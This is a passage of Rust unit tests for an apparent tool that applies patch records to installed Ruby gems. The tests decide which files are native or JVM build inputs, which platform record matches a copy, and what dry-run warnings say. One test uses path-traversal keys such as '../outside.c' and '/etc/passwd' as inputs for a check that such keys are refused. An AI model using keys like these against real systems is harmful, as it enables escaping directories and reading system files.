        std::fs::write(gem_dir.join("lib/a/a.so"), b"stale").unwrap();
        assert!(!marker_holds(&marker, &copy, &scope, &record));

        let mut escaping = marker.clone();
        escaping.lib_artifacts = [("../x".to_string(), hash)].into();
        assert!(!marker_holds(&escaping, &copy, &scope, &record));
    }

    // ── native gems: what is a build input ──────────────────────────────

    /// The gemspec RubyGems writes for an installed gem, as `to_ruby`
    /// shapes it. `platform` is `None` for the `ruby` platform.
    fn to_ruby(name: &str, platform: Option<&str>, extensions: &[&str]) -> String {
        let mut text = format!(
            "# -*- encoding: utf-8 -*-\n# stub: {name} 1.18.3 {} lib\n",
            platform.unwrap_or("ruby")
        );
        text.push_str("\nGem::Specification.new do |s|\n");
        text.push_str(&format!("  s.name = \"{name}\".freeze\n"));
        text.push_str("  s.version = \"1.18.3\".freeze\n");
        if let Some(platform) = platform {
            text.push_str(&format!("  s.platform = \"{platform}\".freeze\n"));
        }
        text.push_str(
            "\n  s.required_rubygems_version = Gem::Requirement.new(\">= 0\".freeze) if \
             s.respond_to? :required_rubygems_version=\n  s.require_paths = [\"lib\".freeze]\n",
        );
        if !extensions.is_empty() {
            let list: Vec<String> = extensions
                .iter()
                .map(|e| format!("\"{e}\".freeze"))
                .collect();
            text.push_str(&format!("  s.extensions = [{}]\n", list.join(", ")));
        }
        text.push_str("  s.rubygems_version = \"3.3.26\".freeze\n");
        text.push_str("  s.installed_by_version = \"4.0.15\".freeze\nend\n");
        text
    }

    /// Files a nokogiri record may change that take part in its build:
    /// the C sources, and what `extconf.rb` builds the vendored libxml2 and
    /// libgumbo from.
    const NOKOGIRI_BUILT: &[&str] = &[
        "Cargo.lock",
        "Cargo.toml",
        "dependencies.yml",
        "ext/java/nokogiri/XmlNode.java",
        "ext/nokogiri/depend",
        "ext/nokogiri/extconf.rb",
        "ext/nokogiri/xml_node.c",
        "gumbo-parser/src/parser.c",
        "gumbo-parser/src/tag_lookup.gperf",
        "patches/libxml2/0100-CVE-2025-0000.patch",
        "patches/libxslt/0001-update-config.guess.patch",
        "ports/archives/libxml2-2.13.6.tar.xz",
        "vendor/libfoo/foo.c",
    ];

    /// Files of the same gem that Ruby loads as they are, or that nothing
    /// loads.
    const NOKOGIRI_PLAIN: &[&str] = &[
        "CHANGELOG.md",
        "Gemfile",
        "LICENSE-DEPENDENCIES.md",
        "LICENSE.md",
        "README.md",
        "bin/nokogiri",
        "doc/guide.md",
        "lib/nokogiri/3.4/nokogiri.bundle",
        "lib/nokogiri/version/constant.rb",
        "lib/nokogiri/xml/node.rb",
        "nokogiri.gemspec",
        "spec/node_spec.rb",
        "test/xml/test_node.rb",
    ];

    fn nokogiri_files(extra: &[&str]) -> HashMap<String, PatchFileInfo> {
        let all: Vec<&str> = NOKOGIRI_BUILT
            .iter()
            .chain(NOKOGIRI_PLAIN)
            .chain(extra)
            .copied()
            .collect();
        files(&all)
    }

    /// A build that read none of a record's inputs is told from one that
    /// read any of them, and nothing is concluded where a read leaves no
    /// trace.
    #[test]
    fn a_build_that_read_none_of_the_inputs_is_told_from_one_that_read_any() {
        let tmp = tempfile::tempdir().unwrap();
        // A kernel watch on Linux, access times elsewhere when the
        // filesystem keeps them.
        if !cfg!(target_os = "linux") && !records_reads(tmp.path()) {
            eprintln!("SKIP: this filesystem does not record reads in access times");
            return;
        }
        let gem_dir = tmp.path().join("gem");
        std::fs::create_dir_all(gem_dir.join("patches/lib")).unwrap();
        std::fs::create_dir_all(gem_dir.join("ext/a")).unwrap();
        std::fs::write(gem_dir.join("ext/a/a.c"), "int a;\n").unwrap();
        std::fs::write(gem_dir.join("patches/lib/0001.patch"), "fix\n").unwrap();
        let scope = NativeScope {
            inputs: vec![
                "ext/a/a.c".to_string(),
                "ext/a/deleted.c".to_string(),
                "patches/lib/0001.patch".to_string(),
            ],
            builds_extensions: true,
            ..NativeScope::default()
        };
        let both = [
            "ext/a/a.c".to_string(),
            "patches/lib/0001.patch".to_string(),
        ];

        // An input the record deletes is not there to watch.
        let watch = watch_inputs(&gem_dir, &scope);
        assert_eq!(watch.inputs, both);
        // Looking at a file, or listing its dir, is not reading it.
        std::fs::metadata(gem_dir.join("ext/a/a.c")).unwrap();
        assert_eq!(std::fs::read_dir(gem_dir.join("ext/a")).unwrap().count(), 1);
        assert_eq!(
            unread_inputs(&gem_dir, &watch, tmp.path()),
            Some(both.to_vec())
        );

        // One read is a build of something the patch changes.
        let watch = watch_inputs(&gem_dir, &scope);
        std::fs::read(gem_dir.join("patches/lib/0001.patch")).unwrap();
        assert_eq!(unread_inputs(&gem_dir, &watch, tmp.path()), None);

        // Nothing to watch, nothing concluded.
        let none = watch_inputs(&gem_dir, &NativeScope::default());
        assert_eq!(unread_inputs(&gem_dir, &none, tmp.path()), None);
        assert!(!tmp.path().join(".socket-patch-read-probe").exists());
    }

    /// In the source-built gem (its gemspec declares the extension)
    /// everything `extconf.rb` may build from is an input, not just the C
    /// files under the script's dir: a record that only adds
    /// `patches/libxml2/<n>.patch` changes the compiled library.
    #[test]
    fn classify_nokogiri_built_from_source() {
        let spec = to_ruby("nokogiri", None, &["ext/nokogiri/extconf.rb"]);
        let facts = SpecFacts::of(&spec, "nokogiri-1.18.3");
        assert_eq!(facts.platform, None);
        let scope = classify(&facts, &nokogiri_files(&["lib/nokogiri/css/parser.y"]));
        let mut expected: Vec<&str> = NOKOGIRI_BUILT.to_vec();
        // A grammar counts in a gem that builds, as before.
        expected.push("lib/nokogiri/css/parser.y");
        expected.sort();
        assert_eq!(scope.inputs, expected);
        assert!(scope.builds_extensions);
        assert_eq!(scope.precompiled, None);
        assert_eq!(
            scope.source_gem().map(|g| g.full_name()).as_deref(),
            Some("nokogiri-1.18.3")
        );

        let only_a_patch = classify(
            &facts,
            &files(&["patches/libxml2/0100-CVE-2025-0000.patch"]),
        );
        assert_eq!(
            only_a_patch.inputs,
            ["patches/libxml2/0100-CVE-2025-0000.patch"]
        );
    }

    /// The precompiled platform gem declares no extensions and still runs
    /// compiled code: the same files are inputs, rebuilt from the
    /// ruby-platform gem of its version. A grammar under `lib/` is not one
    /// (the gem packs its generated parser, which Ruby loads).
    #[test]
    fn classify_nokogiri_precompiled() {
        let spec = to_ruby("nokogiri", Some("arm64-darwin"), &[]);
        let facts = SpecFacts::of(&spec, "nokogiri-1.18.3-arm64-darwin");
        assert_eq!(facts.platform.as_deref(), Some("arm64-darwin"));
        let scope = classify(&facts, &nokogiri_files(&["lib/nokogiri/css/parser.y"]));
        assert_eq!(scope.inputs, NOKOGIRI_BUILT);
        assert!(!scope.builds_extensions);
        assert_eq!(scope.precompiled.as_deref(), Some("arm64-darwin"));
        let source = scope.source_gem().unwrap();
        assert_eq!(source.full_name(), "nokogiri-1.18.3");
        assert_eq!(source.platform, None, "the ruby-platform source gem");

        let ruby_only = classify(&facts, &files(NOKOGIRI_PLAIN));
        assert!(ruby_only.inputs.is_empty(), "{:?}", ruby_only.inputs);
    }

    /// A pure-Ruby gem (no extensions, the `ruby` platform) is classified
    /// as before: whatever its files are called, only a C source under
    /// `ext/` is taken for one, and nothing else needs a build.
    #[test]
    fn classify_pure_ruby_gem_is_unchanged() {
        let spec = to_ruby("rack", None, &[]);
        let facts = SpecFacts::of(&spec, "rack-1.18.3");
        assert_eq!(facts.platform, None);
        let scope = classify(
            &facts,
            &files(&[
                "data/x.yml",
                "lib/rack.rb",
                "patches/a.patch",
                "ports/archives/a.tar.xz",
                "dependencies.yml",
                "Cargo.toml",
                "vendor/x.c",
                "gumbo-parser/src/parser.c",
            ]),
        );
        assert!(scope.inputs.is_empty(), "{:?}", scope.inputs);
        assert!(!scope.builds_extensions);
        assert_eq!(scope.precompiled, None);
        let with_ext = classify(&facts, &files(&["data/x.yml", "ext/x.c"]));
        assert_eq!(with_ext.inputs, ["ext/x.c"]);
    }

    /// The JRuby build of a gem is told by its platform, from the gem's
    /// dir name or its gemspec, and by having nothing for RubyGems to
    /// build. A `java` gem that declares extensions (jruby-launcher
    /// compiles its launcher at install time) is a gem RubyGems built, and
    /// keeps the rebuild every such gem gets.
    #[test]
    fn a_jvm_gem_is_told_by_its_platform() {
        let spec = to_ruby("nokogiri", Some("java"), &[]);
        let facts = SpecFacts::of(&spec, "nokogiri-1.18.3-java");
        assert_eq!(facts.jvm_platform(), Some("java"));
        let declares = to_ruby("jruby-launcher", Some("java"), &["extconf.rb"]);
        let facts = SpecFacts::of(&declares, "jruby-launcher-1.18.3-java");
        assert_eq!(facts.jvm_platform(), None);
        let scope = classify(&facts, &files(&["jrubyexe.cpp", "lib/jruby-launcher.rb"]));
        assert!(scope.builds_extensions);
        assert_eq!(scope.precompiled, None);
        assert_eq!(scope.inputs, ["jrubyexe.cpp"]);
        let universal = to_ruby("json", Some("universal-java-17"), &[]);
        let facts = SpecFacts::of(&universal, "json-1.18.3-universal-java-17");
        assert_eq!(facts.jvm_platform(), Some("universal-java-17"));
        for platform in [None, Some("arm64-darwin"), Some("x86_64-linux-gnu")] {
            let spec = to_ruby("nokogiri", platform, &[]);
            let full_name = match platform {
                Some(p) => format!("nokogiri-1.18.3-{p}"),
                None => "nokogiri-1.18.3".to_string(),
            };
            assert_eq!(
                SpecFacts::of(&spec, &full_name).jvm_platform(),
                None,
                "{platform:?}"
            );
        }
        assert!(is_java_platform("java"));
        assert!(is_java_platform("jruby"));
        assert!(is_java_platform("universal-java-17"));
        for platform in ["arm64-darwin", "x86_64-linux-gnu", "x64-mingw-ucrt"] {
            assert!(!is_java_platform(platform), "{platform}");
        }
    }

    /// What a JVM gem's jars are built from, by name: sources and the build
    /// files of the tools that build them. A jar or a class file is what
    /// they are built into: a record that replaces one whole patches the
    /// code the JVM loads, and is no build input.
    #[test]
    fn jvm_build_inputs_are_told_by_name() {
        for path in [
            "ext/java/nokogiri/XmlNode.java",
            "lib/nokogiri/internals/Helper.JAVA",
            "src/main/kotlin/A.kt",
            "src/main/scala/B.scala",
            "pom.xml",
            "ext/POM.XML",
            "build.xml",
            "build.gradle",
            "build.gradle.kts",
            "Mavenfile",
            "ext/mavenfile",
            // Wherever it sits: a template counts too.
            "templates/pom.xml",
        ] {
            assert!(is_jvm_build_input(path), "{path}");
        }
        for path in [
            "lib/nokogiri/nokogiri.jar",
            "lib/nokogiri/jruby/xerces/xercesImpl.JAR",
            "lib/a/B.class",
            "lib/nokogiri/xml/node.rb",
            "ext/nokogiri/xml_node.c",
            "ext/nokogiri/extconf.rb",
            "dependencies.yml",
            "patches/libxml2/0001.patch",
            "lib/java.rb",
            "lib/jar",
            "lib/.java",
            "pom.xml.bak",
            "docs/build.gradle.md",
            "settings.xml",
        ] {
            assert!(!is_jvm_build_input(path), "{path}");
        }
    }

    /// The per-file rule of a JVM copy: only an input of a C build can be
    /// left out. One the record replaces is taken when the copy ships it,
    /// one it adds never is. Every other file is taken, held or not: a
    /// Ruby file that is missing from the copy is a missing file, not a
    /// file to skip.
    #[test]
    fn a_jvm_copy_takes_the_files_of_its_own_build() {
        let replaces = info(&"a".repeat(64));
        let adds = PatchFileInfo {
            before_hash: String::new(),
            after_hash: "a".repeat(64),
            mode: None,
        };
        // C build inputs the record replaces: taken when the copy holds
        // them (dead code there), skipped when it does not.
        for path in [
            "ext/nokogiri/xml_node.c",
            "ext/nokogiri/extconf.rb",
            "ext/java/nokogiri/XmlNode.java",
            "patches/libxml2/0001.patch",
            "ports/archives/libxml2-2.13.9.tar.xz",
            "gumbo-parser/src/parser.c",
            "lib/nokogiri/include/x.h",
        ] {
            assert!(jvm_takes(path, &replaces, true), "held {path}");
            assert!(!jvm_takes(path, &replaces, false), "not held {path}");
        }
        // Any other file the record replaces is part of every build of
        // the gem: taken whether the copy holds it or not, so that one
        // deleted from the copy fails as a missing file.
        for path in [
            "lib/nokogiri/xml/node.rb",
            "lib/nokogiri.rb",
            "dependencies.yml",
            "lib/nokogiri/nokogiri.jar",
            "bin/nokogiri",
            "README.md",
        ] {
            assert!(jvm_takes(path, &replaces, true), "held {path}");
            assert!(jvm_takes(path, &replaces, false), "not held {path}");
        }
        // Added files a C build alone would read: skipped, even where the
        // copy happens to hold something at the path.
        for path in [
            "ext/nokogiri/new_source.c",
            "ext/nokogiri/include/new.h",
            "ext/java/nokogiri/New.java",
            "patches/libxml2/0100-fix.patch",
            "ports/patches/libxml2/0100-fix.patch",
            "ports/archives/libxml2-2.13.9.tar.xz",
            "lib/nokogiri/extra.h",
            "gumbo-parser/src/new.c",
            "Cargo.toml",
            "CMakeLists.txt",
            "extconf.rb",
        ] {
            assert!(!jvm_takes(path, &adds, false), "{path}");
            assert!(!jvm_takes(path, &adds, true), "held {path}");
        }
        // Any other added file is created.
        for path in [
            "lib/nokogiri/xml/new_helper.rb",
            "lib/nokogiri/data.yml",
            "data/entities.json",
            "lib/nokogiri/extra.jar",
            "README.md",
        ] {
            assert!(jvm_takes(path, &adds, false), "{path}");
        }
        // A key that could leave the gem dir is never dropped quietly: the
        // apply engine refuses the record for it.
        for path in ["../outside.c", "/etc/passwd", "ext/../../x.c", ""] {
            assert!(jvm_takes(path, &adds, false), "{path:?}");
            assert!(jvm_takes(path, &replaces, false), "{path:?}");
        }
    }

    /// The sources of a JVM gem's jars keep a record from being a build of
    /// the patch only when the record does not bring the compiled code
    /// itself: the copy's own platform's record is the `java` gem's diff,
    /// and a record that replaces or adds a jar or a class file carries
    /// what the JVM loads.
    #[test]
    fn jvm_sources_hold_up_only_a_record_without_the_compiled_code() {
        let ruby = "pkg:gem/a@1?platform=ruby";
        let source_only = files(&["ext/java/a/A.java", "lib/a.rb"]);
        for key in [ruby, "pkg:gem/a@1", "pkg:gem/a@1?platform=arm64-darwin"] {
            assert_eq!(
                jvm_unbuilt_inputs("java", key, &source_only),
                ["ext/java/a/A.java"],
                "{key}"
            );
        }
        // The copy's own record, whichever JVM platform it is.
        assert!(jvm_unbuilt_inputs("java", "pkg:gem/a@1?platform=java", &source_only).is_empty());
        assert!(jvm_unbuilt_inputs(
            "universal-java-17",
            "pkg:gem/a@1?platform=universal-java-17",
            &source_only
        )
        .is_empty());
        assert_eq!(
            jvm_unbuilt_inputs(
                "universal-java-17",
                "pkg:gem/a@1?platform=java",
                &source_only
            ),
            ["ext/java/a/A.java"]
        );
        // The record brings the jar (or a class) built from the source.
        for compiled in ["lib/a/a.jar", "lib/a/A.class", "lib/a/B.JAR"] {
            let with_code = files(&["ext/java/a/A.java", "pom.xml", compiled]);
            assert!(
                jvm_unbuilt_inputs("java", ruby, &with_code).is_empty(),
                "{compiled}"
            );
            assert!(is_compiled_jvm_code(compiled), "{compiled}");
        }
        for path in ["lib/a.rb", "lib/jar", "lib/.jar", "ext/java/a/A.java"] {
            assert!(!is_compiled_jvm_code(path), "{path}");
        }
        // No source, nothing held up.
        assert!(jvm_unbuilt_inputs("java", ruby, &files(&["lib/a.rb", "ext/a/a.c"])).is_empty());
        // Sorted, every one of them.
        assert_eq!(
            jvm_unbuilt_inputs("java", ruby, &files(&["pom.xml", "ext/java/a/A.java"])),
            ["ext/java/a/A.java", "pom.xml"]
        );
    }

    /// `--no-gem-native-rebuild` warns in the tense of the run: a dry run
    /// writes nothing and says what `apply` would do.
    #[test]
    fn the_opt_out_warning_of_a_dry_run_says_what_apply_would_do() {
        for jars in [false, true] {
            let (code, wet) = opted_out_warning("pkg:gem/a@1", "ext/a/a.c", jars, false);
            assert_eq!(code, NOT_REBUILT_REASON);
            assert!(wet.contains("written without rebuilding"), "{wet}");
            assert!(!wet.contains("would"), "{wet}");
            let (code, dry) = opted_out_warning("pkg:gem/a@1", "ext/a/a.c", jars, true);
            assert_eq!(code, NOT_REBUILT_REASON);
            assert!(
                dry.starts_with("pkg:gem/a@1: dry run: ")
                    && dry.contains("apply would write them without rebuilding")
                    && dry.contains("vex would not attest it"),
                "{dry}"
            );
            assert!(!dry.contains(", written "), "{dry}");
            for text in [&wet, &dry] {
                assert!(text.contains("(--no-gem-native-rebuild)"), "{text}");
                assert!(text.contains("(ext/a/a.c)"), "{text}");
            }
        }
    }

    /// A hand-laid JVM copy of the gem `a`: its Ruby file, a C source it
    /// ships as dead weight, a Java source and the jar built from it.
    fn jvm_gem(home: &Path) -> GemCopy {
        let gem_dir = home.join("gems/a-1-java");
        for (rel, bytes) in [
            ("lib/a.rb", &b"require 'a/a.jar'\n"[..]),
            ("lib/a/a.jar", b"PK jar"),
            ("ext/a/a.c", b"int a;"),
            ("ext/java/a/A.java", b"class A {}"),
        ] {
            let path = gem_dir.join(rel);
            std::fs::create_dir_all(path.parent().unwrap()).unwrap();
            std::fs::write(path, bytes).unwrap();
        }
        std::fs::create_dir_all(home.join("specifications")).unwrap();
        std::fs::write(
            home.join("specifications/a-1-java.gemspec"),
            "Gem::Specification.new do |s|\n  s.name = \"a\".freeze\n  \
             s.version = \"1\".freeze\n  s.platform = \"java\".freeze\n  \
             s.require_paths = [\"lib\".freeze]\nend\n",
        )
        .unwrap();
        GemCopy::of(&gem_dir).unwrap()
    }

    fn sorted_keys(files: &HashMap<String, PatchFileInfo>) -> Vec<String> {
        let mut keys: Vec<String> = files.keys().cloned().collect();
        keys.sort();
        keys
    }

    /// The record a JVM copy is judged by, wherever a record is compared
    /// with an installed copy: matching a release variant, `apply --check`,
    /// `vex` and `rollback` all read it through the same rule.
    #[tokio::test]
    async fn a_jvm_copy_is_judged_by_the_files_it_takes() {
        let tmp = tempfile::tempdir().unwrap();
        let copy = jvm_gem(&tmp.path().join("jruby"));
        let added = |after: &str| PatchFileInfo {
            before_hash: String::new(),
            after_hash: after.repeat(64),
            mode: None,
        };
        let record: HashMap<String, PatchFileInfo> = [
            ("lib/a.rb".to_string(), info(&"1".repeat(64))),
            ("ext/a/a.c".to_string(), info(&"2".repeat(64))),
            // A jar the record replaces whole.
            ("lib/a/a.jar".to_string(), info(&"8".repeat(64))),
            // A C source this build does not ship: left out.
            ("ext/a/gone.c".to_string(), info(&"3".repeat(64))),
            // A Ruby file the copy lacks: part of every build of the gem,
            // so it is taken, and missing.
            ("lib/a/missing.rb".to_string(), info(&"4".repeat(64))),
            // Added files: a library patch, and a Ruby file.
            ("patches/lib/0001.patch".to_string(), added("5")),
            ("lib/a/new.rb".to_string(), added("6")),
        ]
        .into();
        let taken = [
            "ext/a/a.c",
            "lib/a.rb",
            "lib/a/a.jar",
            "lib/a/missing.rb",
            "lib/a/new.rb",
        ];
        let gem = InstalledGem::at(&copy.gem_dir).await;

        // The ruby-platform record, qualified or not, is read file by file.
        for purl in ["pkg:gem/a@1", "pkg:gem/a@1?platform=ruby"] {
            let view = jvm_record(&copy.gem_dir, "java", purl, &record).await;
            assert_eq!(sorted_keys(&view.files), taken, "{purl}");
            // A replaced jar is a file like any other, not a build input.
            assert!(view.jvm_inputs.is_empty(), "{purl}: {:?}", view.jvm_inputs);
            assert_eq!(
                sorted_keys(&*gem.record_files(purl, &record).await),
                taken,
                "{purl}"
            );
            assert_eq!(
                sorted_keys(&*installed_files(&copy.gem_dir, purl, &record).await),
                taken,
                "{purl}"
            );
            assert_eq!(
                sorted_keys(&rollback_files(&copy.gem_dir, purl, &record).await),
                taken,
                "{purl}"
            );
            let telling = discriminating_files(&copy.gem_dir, purl, &record).await;
            assert_eq!(sorted_keys(&telling), taken, "{purl}");
        }
        // A record qualified for a platform names the archive it was
        // written for, the copy's own included: every file of it is
        // required, in every reader, and one the copy lacks is missing.
        for purl in [
            "pkg:gem/a@1?platform=java",
            "pkg:gem/a@1?platform=arm64-darwin",
        ] {
            let view = jvm_record(&copy.gem_dir, "java", purl, &record).await;
            assert_eq!(view.files, record, "{purl}");
            let whole = gem.record_files(purl, &record).await;
            assert!(matches!(whole, std::borrow::Cow::Borrowed(_)), "{purl}");
            assert_eq!(
                *installed_files(&copy.gem_dir, purl, &record).await,
                record,
                "{purl}"
            );
            assert_eq!(
                rollback_files(&copy.gem_dir, purl, &record).await,
                record,
                "{purl}"
            );
            let telling = discriminating_files(&copy.gem_dir, purl, &record).await;
            assert_eq!(*telling, record, "{purl}");
        }
        // Nothing is built for such a copy, so no marker is asked for: C
        // sources, a library patch and a replaced jar are no build inputs
        // there.
        let purl = "pkg:gem/a@1?platform=ruby";
        assert_eq!(
            verify_native_build(&copy.gem_dir, purl, &record).await,
            Ok(())
        );
        assert_eq!(gem.verify_native_build(purl, &record).await, Ok(()));

        // A record of a C build alone: no file of it is part of this build.
        let c_only: HashMap<String, PatchFileInfo> =
            [("patches/lib/0001.patch".to_string(), added("5"))].into();
        assert!(installed_files(&copy.gem_dir, purl, &c_only)
            .await
            .is_empty());
        assert!(rollback_files(&copy.gem_dir, purl, &c_only)
            .await
            .is_empty());
        assert_eq!(
            verify_native_build(&copy.gem_dir, purl, &c_only).await,
            Ok(())
        );

        // A ruby-platform record that changes what the jars were built
        // from, and brings no jar, is never attested, whether the copy
        // ships that source or not.
        let own = "pkg:gem/a@1?platform=java";
        for jvm_key in ["ext/java/a/A.java", "ext/java/a/Gone.java", "pom.xml"] {
            let mut with_java = record.clone();
            with_java.remove("lib/a/a.jar");
            with_java.insert(jvm_key.to_string(), info(&"7".repeat(64)));
            let view = jvm_record(&copy.gem_dir, "java", purl, &with_java).await;
            assert_eq!(view.jvm_inputs, [jvm_key]);
            // Only a C build input the copy lacks is left out.
            assert_eq!(
                view.files.contains_key(jvm_key),
                jvm_key != "ext/java/a/Gone.java",
                "{jvm_key}"
            );
            assert_eq!(
                verify_native_build(&copy.gem_dir, purl, &with_java).await,
                Err(NOT_REBUILT_REASON.to_string()),
                "{jvm_key}"
            );
            // The same record with the jar built from it is the patch.
            let mut with_jar = with_java.clone();
            with_jar.insert("lib/a/a.jar".to_string(), info(&"8".repeat(64)));
            assert_eq!(
                verify_native_build(&copy.gem_dir, purl, &with_jar).await,
                Ok(()),
                "{jvm_key}"
            );
            // And the copy's own record is the java gem's diff, whole.
            let strict = jvm_record(&copy.gem_dir, "java", own, &with_java).await;
            assert!(strict.jvm_inputs.is_empty(), "{jvm_key}");
            assert_eq!(strict.files, with_java, "{jvm_key}");
            assert_eq!(
                verify_native_build(&copy.gem_dir, own, &with_java).await,
                Ok(()),
                "{jvm_key}"
            );
        }

        // Of the records of one version, the copy's own is the one that
        // names its platform; an MRI copy and a bare dir have none.
        let keys = [purl, "pkg:gem/a@1?platform=arm64-darwin", own];
        assert_eq!(own_platform_records(&copy.gem_dir, keys).await, [own]);
        assert!(own_platform_records(&copy.gem_dir, [purl]).await.is_empty());
        assert!(own_platform_records(tmp.path(), keys).await.is_empty());

        // Any other copy takes the record as it is.
        let mri = precompiled_gem(&tmp.path().join("mri"));
        let whole = installed_files(&mri.gem_dir, purl, &record).await;
        assert!(matches!(whole, std::borrow::Cow::Borrowed(_)));
        assert_eq!(*whole, record);
        assert_eq!(*installed_files(tmp.path(), purl, &record).await, record);

        // Except an entry that fixes a file's permissions alone, of a file
        // the copy does not hold: there is no bit to clear, so the copy
        // takes the record without it (a precompiled gem never shipped
        // its `ext/` sources). The same entry of a file it holds stays,
        // and so does an unchanged-content entry without a mode, which is
        // the record shape that existed before modes.
        use crate::manifest::schema::FileMode;
        let entry = |mode: Option<&str>| PatchFileInfo {
            before_hash: "a".repeat(64),
            after_hash: "a".repeat(64),
            mode: mode.map(|m| FileMode::parse(m).unwrap()),
        };
        std::fs::create_dir_all(mri.gem_dir.join("lib")).unwrap();
        std::fs::write(mri.gem_dir.join("lib/held.rb"), b"x").unwrap();
        let with_modes: HashMap<String, PatchFileInfo> = HashMap::from([
            ("ext/a/absent.c".to_string(), entry(Some("0644"))),
            ("lib/held.rb".to_string(), entry(Some("0644"))),
            ("lib/absent_without_mode.rb".to_string(), entry(None)),
        ]);
        let taken = installed_files(&mri.gem_dir, purl, &with_modes).await;
        assert_eq!(
            sorted_keys(&taken),
            ["lib/absent_without_mode.rb", "lib/held.rb"]
        );
        let telling = discriminating_files(&mri.gem_dir, purl, &with_modes).await;
        assert!(!telling.contains_key("ext/a/absent.c"));
        assert_eq!(
            sorted_keys(&rollback_files(&mri.gem_dir, purl, &with_modes).await),
            ["lib/absent_without_mode.rb", "lib/held.rb"]
        );
    }

    /// With a record for the copy's own platform in the manifest, that
    /// record alone is the copy's for every reader that selects records:
    /// the ruby-platform record, which would match a JRuby copy by taking
    /// no file of it, is not selected beside it. Without one, or when the
    /// copy's own record is for other bytes, the selection is as it was.
    #[tokio::test]
    async fn a_copys_own_platform_record_is_selected_alone() {
        use crate::patch::apply::{select_installed_variants, select_installed_variants_any};
        let tmp = tempfile::tempdir().unwrap();
        let copy = jvm_gem(&tmp.path().join("jruby"));
        let ruby = "pkg:gem/a@1?platform=ruby";
        let own = "pkg:gem/a@1?platform=java";
        let c_only: HashMap<String, PatchFileInfo> = [(
            "patches/lib/0001.patch".to_string(),
            PatchFileInfo {
                before_hash: String::new(),
                after_hash: "5".repeat(64),
                mode: None,
            },
        )]
        .into();
        let jar = |before: &[u8]| -> HashMap<String, PatchFileInfo> {
            [(
                "lib/a/a.jar".to_string(),
                PatchFileInfo {
                    before_hash: compute_git_sha256_from_bytes(before),
                    after_hash: "8".repeat(64),
                    mode: None,
                },
            )]
            .into()
        };
        let (its_jar, another_jar) = (jar(b"PK jar"), jar(b"PK another jar"));

        // Alone, the ruby-platform record matches the copy.
        assert_eq!(
            select_installed_variants(&copy.gem_dir, &[(ruby, &c_only)]).await,
            [0]
        );
        // Beside the copy's own record it is not the copy's.
        let both = [(ruby, &c_only), (own, &its_jar)];
        assert_eq!(select_installed_variants(&copy.gem_dir, &both).await, [1]);
        assert_eq!(
            select_installed_variants_any(std::slice::from_ref(&copy.gem_dir), &both).await,
            [1]
        );
        // An own-platform record written for other bytes does not match,
        // and takes nothing from the record that does.
        let other_bytes = [(ruby, &c_only), (own, &another_jar)];
        assert_eq!(
            select_installed_variants(&copy.gem_dir, &other_bytes).await,
            [0]
        );
        // A copy of another platform keeps what it matched.
        let mri = precompiled_gem(&tmp.path().join("mri"));
        let c_source: HashMap<String, PatchFileInfo> = [(
            "ext/a/a.c".to_string(),
            PatchFileInfo {
                before_hash: compute_git_sha256_from_bytes(b"int a;"),
                after_hash: "2".repeat(64),
                mode: None,
            },
        )]
        .into();
        let for_mri = [(ruby, &c_source), (own, &its_jar)];
        assert_eq!(select_installed_variants(&mri.gem_dir, &for_mri).await, [0]);
        // Over both copies, each takes its own.
        assert_eq!(
            select_installed_variants_any(&[mri.gem_dir.clone(), copy.gem_dir.clone()], &for_mri)
                .await,
            [0, 1]
        );
    }

    /// A record that names another platform than the copy's gemspec does
    /// is not the copy's (#2520), and the first file only the other build
    /// holds as recorded is named as the evidence: the builds of a version
    /// share their sources, so the one file a record is otherwise matched
    /// by does not tell them apart. A record of shared files alone is
    /// another build's too, with no file named.
    #[tokio::test]
    async fn a_record_of_another_build_is_told_by_its_own_files() {
        use crate::patch::apply::select_installed_variants;
        let tmp = tempfile::tempdir().unwrap();
        // An `arm64-darwin` copy: `ext/a/a.c` and a `.bundle` per Ruby.
        let copy = precompiled_gem(tmp.path());
        let replaces = |before: &[u8]| PatchFileInfo {
            before_hash: compute_git_sha256_from_bytes(before),
            after_hash: "2".repeat(64),
            mode: None,
        };
        let adds = || PatchFileInfo {
            before_hash: String::new(),
            after_hash: "2".repeat(64),
            mode: None,
        };
        let shared = ("ext/a/a.c".to_string(), replaces(b"int a;"));
        let sources: HashMap<String, PatchFileInfo> = [shared.clone()].into();
        let with = |path: &str, info: PatchFileInfo| -> HashMap<String, PatchFileInfo> {
            [shared.clone(), (path.to_string(), info)].into()
        };
        let linux = "pkg:gem/a@1?platform=x86_64-linux-gnu";
        let own = "pkg:gem/a@1?platform=arm64-darwin";
        let told = |record: HashMap<String, PatchFileInfo>| {
            let dir = copy.gem_dir.clone();
            async move {
                let another = another_builds_record(&dir, linux, &record).await;
                let selected = select_installed_variants(&dir, &[(linux, &record)]).await;
                assert_eq!(another.is_none(), selected == [0], "{record:?}");
                another.map(|a| (a.file.map(str::to_string), a.absent))
            }
        };

        // A replaced file the copy does not hold, compiled or not.
        let lacks = with("lib/a/3.4/a.so", replaces(b"ELF"));
        assert_eq!(
            another_builds_record(&copy.gem_dir, linux, &lacks).await,
            Some(AnotherBuild {
                file: Some("lib/a/3.4/a.so"),
                absent: true,
                recorded: "x86_64-linux-gnu".to_string(),
                installed: "arm64-darwin".to_string(),
            })
        );
        assert_eq!(
            told(with("lib/a/only_there.rb", replaces(b"x"))).await,
            Some((Some("lib/a/only_there.rb".to_string()), true))
        );
        // Compiled code at the copy's own path, built for the other
        // platform: replaced, or added over what is there.
        for info in [replaces(b"another build"), adds()] {
            assert_eq!(
                told(with("lib/a/3.4/a.bundle", info)).await,
                Some((Some("lib/a/3.4/a.bundle".to_string()), false))
            );
        }
        // Compiled code the record adds is one build's alone: it is not
        // written into another build's copy.
        for path in ["lib/a/3.5/a.so", "lib/a/a.jar"] {
            assert_eq!(
                told(with(path, adds())).await,
                Some((Some(path.to_string()), true)),
            );
        }

        // A record of shared files alone is another build's all the same,
        // and so is one that adds a source file: no file of it is named.
        let shared_only = Some((None, false));
        assert_eq!(told(sources.clone()).await, shared_only);
        assert_eq!(told(with("lib/a/new.rb", adds())).await, shared_only);
        // Other content in a file both builds hold names no file either:
        // an edit, or an earlier patch, says nothing of the build.
        let edited: HashMap<String, PatchFileInfo> =
            [("ext/a/a.c".to_string(), replaces(b"int b;"))].into();
        assert_eq!(
            another_builds_record(&copy.gem_dir, linux, &edited)
                .await
                .map(|a| a.file),
            Some(None)
        );

        // Nor does what the engine reports itself or leaves out: a path
        // that cannot be read as a file, an unsafe key, and an entry that
        // fixes the permissions alone of a file the copy does not hold.
        use crate::manifest::schema::FileMode;
        let mode_only = PatchFileInfo {
            before_hash: "a".repeat(64),
